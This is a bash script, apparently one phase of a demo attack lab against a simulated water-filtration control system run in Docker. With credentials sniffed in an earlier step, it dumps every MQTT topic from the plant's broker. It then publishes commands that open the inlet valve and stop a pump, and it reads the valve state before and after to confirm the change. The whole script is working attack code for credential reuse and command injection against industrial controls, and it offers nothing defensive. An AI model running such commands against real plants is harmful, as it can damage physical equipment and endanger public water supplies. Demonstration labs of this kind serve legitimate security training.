#!/usr/bin/env bash
# FAZA 4-5 — with the sniffed credentials, enumerate the plant and inject a command.
source "$(dirname "$0")/lib.sh"
BIP="$(broker_ip)"
[ -f "$OUT/creds.env" ] && source "$OUT/creds.env"
USER="${SNIFFED_USER:-${1:-}}"; PASS="${SNIFFED_PASS:-${2:-}}"
if [ -z "${USER:-}" ] || [ -z "${PASS:-}" ]; then
  echo "No sniffed credentials. Run 02-sniff.sh first, or pass user and pass as arguments." >&2
  exit 1
fi
AUTH=(-u "$USER" -P "$PASS")

rule "FAZA 4 — enumerate every topic with the stolen credentials ($USER)"
timeout 4 mosquitto_sub -h "$BIP" -p "$PORT" "${AUTH[@]}" -t '#' -v 2>&1 | sort -u | tee "$OUT/answer.txt" | sed 's/^/  /' | head -30 || true
echo "  ... full dump in $OUT/answer.txt"

rule "FAZA 5 — the valve before the attack"
timeout 3 mosquitto_sub -h "$BIP" -p "$PORT" "${AUTH[@]}" -t 'ibis/water_filtration/components/inlet_valve/state' -C 1 2>&1 | sed 's/^/  inlet_valve state = /' || true

rule "FAZA 5 — INJECT: open the inlet valve"
echo "  \$ mosquitto_pub -t ibis/water_filtration/commands/valve/inlet -m 1"
mosquitto_pub -h "$BIP" -p "$PORT" "${AUTH[@]}" -t 'ibis/water_filtration/commands/valve/inlet' -m '1'
echo "  ... and stop pump 1 for good measure"
mosquitto_pub -h "$BIP" -p "$PORT" "${AUTH[@]}" -t 'ibis/water_filtration/commands/pump/1' -m '0'
sleep 2

rule "FAZA 5 — the valve after the attack"
timeout 3 mosquitto_sub -h "$BIP" -p "$PORT" "${AUTH[@]}" -t 'ibis/water_filtration/components/inlet_valve/state' -C 1 2>&1 | sed 's/^/  inlet_valve state = /' || true
echo "  1 = open. A read-only console's stolen password just moved a physical actuator."
echo "  Watch the plant: docker compose logs -f ics-plant"
